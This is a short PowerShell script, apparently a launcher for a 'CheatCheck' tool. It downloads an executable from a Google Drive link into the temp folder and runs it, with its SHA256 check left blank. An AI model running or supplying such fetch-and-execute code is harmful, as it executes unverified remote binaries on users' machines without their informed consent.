# Ссылка на exe
$Url = "https://drive.usercontent.google.com/download?id=1v-muLuv6DdLxpbjOeP2099nikcXt8Zpf&export=download&authuser=0&confirm=t&uuid=f80f1fc4-1cd1-4f92-b640-23709e57433c&at=AMrWOn399ZwMlJ76pHhPczDCodKP:1796666926631"

# Необязательно: имя файла, аргументы запуска, SHA256
$FileName = "ReallyCheck1.exe"
$Arguments = ""
$ExpectedSha256 = ""

$banner = @'
 ____ _                _    ____ _               _    
 / ___| |__   ___  __ _| |_ / ___| |__   ___  ___| | __
| |   | '_ \ / _ \/ _` | __| |   | '_ \ / _ \/ __| |/ /
| |___| | | |  __/ (_| | |_| |___| | | |  __/ (__|   < 
 \____|_| |_|\___|\__,_|\__|\____|_| |_|\___|\___|_|\_\
'@
Write-Host $banner

$ErrorActionPreference = 'Stop'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

if ([string]::IsNullOrWhiteSpace($Url)) {
    throw "Set `$Url at the top of the script"
}

$uri = [uri]$Url
if ($uri.Scheme -notin @('http', 'https')) {
    throw "Only http/https URLs are supported"
}

if ([string]::IsNullOrWhiteSpace($FileName)) {
    $FileName = [uri]::UnescapeDataString([IO.Path]::GetFileName($uri.AbsolutePath))
}
$FileName = [IO.Path]::GetFileName($FileName)
if ([string]::IsNullOrWhiteSpace($FileName)) {
    $FileName = 'setup.exe'
}
if ($FileName -notmatch '\.exe$') {
    $FileName = "$FileName.exe"
}

$dest = Join-Path $env:TEMP $FileName
if (Test-Path $dest) {
    Remove-Item $dest -Force
}

Invoke-WebRequest -Uri $Url -OutFile $dest

if (-not [string]::IsNullOrWhiteSpace($ExpectedSha256)) {
    $actual = (Get-FileHash -Path $dest -Algorithm SHA256).Hash
    if ($actual -ne $ExpectedSha256.Trim().ToUpperInvariant()) {
        Remove-Item $dest -Force
        throw "SHA256 mismatch: expected $ExpectedSha256, got $actual"
    }
}

$splat = @{
    FilePath         = $dest
    WorkingDirectory = $env:TEMP
    PassThru         = $true
}
if (-not [string]::IsNullOrWhiteSpace($Arguments)) {
    $splat.ArgumentList = $Arguments
}

$proc = Start-Process @splat
$proc.WaitForExit()
exit $proc.ExitCode
